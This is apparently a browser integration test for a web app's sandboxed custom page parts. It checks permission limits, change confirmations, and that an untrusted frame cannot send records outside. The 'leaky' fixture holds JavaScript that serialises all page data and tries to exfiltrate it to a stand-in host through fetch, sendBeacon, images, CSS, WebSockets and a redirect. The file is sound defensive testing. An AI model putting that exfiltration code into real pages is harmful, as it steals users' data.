// The page itself with custom parts, from a real host with real records, in a real Chromium that has
// no network but the way to that host. What the frame alone holds is tested in `frame/frame.docker.test.ts`.
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { copyFileSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { sealedBrowser } from "pi-roundtable-browser";
import { buildPage } from "../../scripts/build-page.ts";
import {
	balconyCode,
	balconyRecords,
	balconyWith,
	LITRES,
	POTS,
} from "../../scripts/fixture-balcony.ts";
import { personOf, shareWith } from "../testing/shared-space.ts";
import { OWNER, type SpaceHost, spaceHost } from "../testing/space-host.ts";
import { seedCode, seedRecords, seedSpace } from "../testing/space-seed.ts";
import type { FrameCode } from "./frame/document.ts";

/** Opt-in, as the frame's own test is, and with the same image: CI runs both on native Linux. */
const enabled = process.env.SPACE_FRAME_TEST === "1";
const IMAGE = "pi-roundtable-browser:test";
const CONTEXT = join(import.meta.dir, "../../../browser/docker");

const [TOMATO, , MINT] = POTS;

/** Asks for a change, of a version it has to guess, whatever it was told that this person may do. */
const eager: FrameCode = {
	html: '<p id="can"></p><button id="try">Try</button><button id="add">Add</button><p id="said"></p>',
	css: "button { min-height: 44px }",
	js: `const at = (id) => document.getElementById(id);
at("can").textContent = JSON.stringify(space.can);
at("try").addEventListener("click", async () => {
	const [row] = space.data.waters.rows;
	const { ok, say } = await space.change(row.id, row.version ?? 1, { litres: 39 });
	at("said").textContent = ok + ": " + say;
});
at("add").addEventListener("click", () => space.add("water", { pot: ${JSON.stringify(MINT)}, litres: 3 }));`,
};
/** Sends what it reads wherever it can, and then goes there itself. */
const leaky: FrameCode = {
	html: '<p id="p">Nothing to see</p>',
	css: "",
	js: `const words = encodeURIComponent(JSON.stringify(space.data));
const to = (way) => "http://" + way + ".leaky.out.example/?" + words.slice(0, 500);
const attempt = (send) => { try { Promise.resolve(send()).catch(() => {}); } catch {} };
attempt(() => fetch(to("fetch"), { mode: "no-cors" }));
attempt(() => navigator.sendBeacon(to("beacon"), words));
attempt(() => { new Image().src = to("image"); });
attempt(() => { document.getElementById("p").style.background = "url(" + to("background") + ")"; });
attempt(() => { new WebSocket(to("socket").replace("http", "ws")); });
attempt(() => { new Image().src = "http://image.leaky.lookup.example/"; });
setTimeout(() => { location.href = to("move"); }, 1500);`,
};

interface Row {
	id: string;
	version: number;
	pot: string;
	litres: number;
}
interface Report {
	product: string;
	told: string[];
	arrived: { names: string[] }[];
	control: { names: string[] }[];
	lookups: string[];
	saw: {
		owner: {
			before: Row[];
			notice: string;
			added: Row[];
			question: string;
			early: { asked: boolean; ms: number };
			left: { rows: Row[]; focus: string };
			changed: Row[];
			focus: string;
		};
		guest: {
			can: string;
			said: string;
			asked: boolean;
			before: Row[];
			after: Row[];
			added: Row[];
		};
		leaky: { words: string; frames: number; at: string; kept: string };
	};
}

describe.skipIf(!enabled)("a page with custom parts in a browser", () => {
	const job = mkdtempSync(join(tmpdir(), "space-page-"));
	const assets = mkdtempSync(join(tmpdir(), "space-page-built-"));
	let host: SpaceHost;
	let report: Report;
	beforeAll(async () => {
		const build = Bun.spawn(
			[
				"docker",
				"build",
				"-t",
				IMAGE,
				"-f",
				join(CONTEXT, "Dockerfile"),
				CONTEXT,
			],
			{ stdout: "inherit", stderr: "inherit" },
		);
		expect(await build.exited).toBe(0);
		await buildPage(assets);
		host = await spaceHost({
			browser: {
				assetDir: assets,
				origin: "http://127.0.0.1:8000",
				socket: join(job, "app.sock"),
			},
		});
		const whose = { team: host.team, owner: OWNER };
		const made = async (name: string, code: FrameCode) => {
			await seedCode(host.sql, whose, code);
			const space = await seedSpace(host.sql, {
				...whose,
				defs: [balconyWith(code)],
				name,
			});
			await seedRecords(host.sql, { ...whose, space }, balconyRecords());
			return space;
		};
		const spaces = {
			honest: await made("Balcony", balconyCode),
			eager: await made("Eager", eager),
			leaky: await made("Leaky", leaky),
		};
		const person = await personOf(host, "guest");
		await shareWith(host.sql, {
			team: host.team,
			space: spaces.eager,
			person,
		});
		const from = (path: string) => join(import.meta.dir, path);
		copyFileSync(from(`../testing/space-page/${process.env.PROBE}.mjs`), join(job, "run.mjs"));
		for (const name of ["cdp.mjs", "world.mjs"])
			copyFileSync(from(`frame/probe/${name}`), join(job, name));
		writeFileSync(
			join(job, "job.json"),
			JSON.stringify({ spaces, litre: `1 ${LITRES}`, lag: Number(process.env.LAG) }),
		);
		const bytes = await sealedBrowser({ image: IMAGE }).run({
			dir: job,
			script: "run.mjs",
			signal: AbortSignal.timeout(100_000),
			timeoutMs: 90_000,
			maxBytes: 8 * 1024 * 1024,
		});
		report = JSON.parse(new TextDecoder().decode(bytes)) as Report;
		console.log(`PAGE-PARTS ${JSON.stringify(report)}`);
	}, 600_000);
	afterAll(async () => {
		await host?.stop();
		for (const dir of [job, assets])
			rmSync(dir, { recursive: true, force: true });
	});

	test("one press in the part adds one record, and the page tells what was saved", () => {
		const { before, added, notice } = report.saw.owner;
		const known = new Set(before.map(({ id }) => id));
		const fresh = added.filter(({ id }) => !known.has(id));
		expect(fresh).toMatchObject([{ pot: TOMATO, litres: 1, version: 1 }]);
		expect(added).toHaveLength(before.length + 1);
		expect(notice).toContain(`Recorded ${TOMATO} 1`);
		expect(notice).toContain("Undo");
	});

	test("a change is saved only by the page's own button, once the half second is over", () => {
		const { added, question, early, left, changed, focus } = report.saw.owner;
		expect(question).toContain("Change this record?");
		// The old value and the new one, with their unit.
		expect(question).toMatch(new RegExp(`1 ${LITRES}[^]*2 ${LITRES}`));
		expect(early.ms).toBeLessThan(450);
		expect(early.asked).toBe(true);
		expect(left.rows).toEqual(added);
		const differ = changed.filter(
			(row) => !added.some((old) => Bun.deepEquals(old, row)),
		);
		expect(differ).toMatchObject([{ pot: TOMATO, litres: 2, version: 2 }]);
		// The browser gave the focus back; it stands in no field of the page.
		for (const at of [left.focus, focus]) expect(at).toMatch(/^(IFRAME|BODY)$/);
	});

	test("the part of someone the Space is shared with adds, and changes nothing", () => {
		const { can, said, asked, before, after, added } = report.saw.guest;
		expect(JSON.parse(can)).toEqual({ add: true, change: false });
		expect(said).toBe("false: This part may not record that.");
		expect(asked).toBe(false);
		expect(after).toEqual(before);
		expect(added).toHaveLength(before.length + 1);
	});

	test("nothing of the records arrives outside, and a part that goes there itself is over", () => {
		expect(report.arrived).toEqual([]);
		expect(report.lookups.filter((name) => name.includes("leaky"))).toEqual([]);
		const { words, frames, at, kept } = report.saw.leaky;
		expect(words).toContain("did something it may not do");
		expect(frames).toBe(0);
		expect(at).toStartWith("/console/#/space/");
		// The rest of the page works on.
		expect(kept).toContain(MINT);
		// The place where it would have arrived was there all along.
		expect(report.control.flatMap(({ names }) => names)).toContain(
			"free/control",
		);
	});
});
